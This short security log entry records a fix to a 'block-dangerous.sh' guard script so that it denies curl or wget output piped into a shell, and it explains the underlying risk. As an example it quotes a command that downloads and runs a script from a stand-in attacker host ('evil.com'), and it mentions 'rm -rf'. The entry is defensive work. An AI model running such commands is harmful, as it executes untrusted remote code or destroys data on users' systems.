## 2024-05-24 - [Prevent remote script execution via curl/wget piping]
**Vulnerability:** The `block-dangerous.sh` script did not prevent executing remote scripts directly by piping `curl` or `wget` output to a shell (e.g., `curl http://evil.com/malware.sh | bash`), which is a severe command injection vector.
**Learning:** Dangerous commands can be constructed not just with destructive binaries like `rm -rf` but also by composing innocent binaries (`curl`) with shell execution (`bash`).
**Prevention:** Implemented a regex check in `block-dangerous.sh` to explicitly deny any command where `curl` or `wget` is piped (`|`) into `bash`, `sh`, `zsh`, `ksh`, `tcsh`, or `csh`.
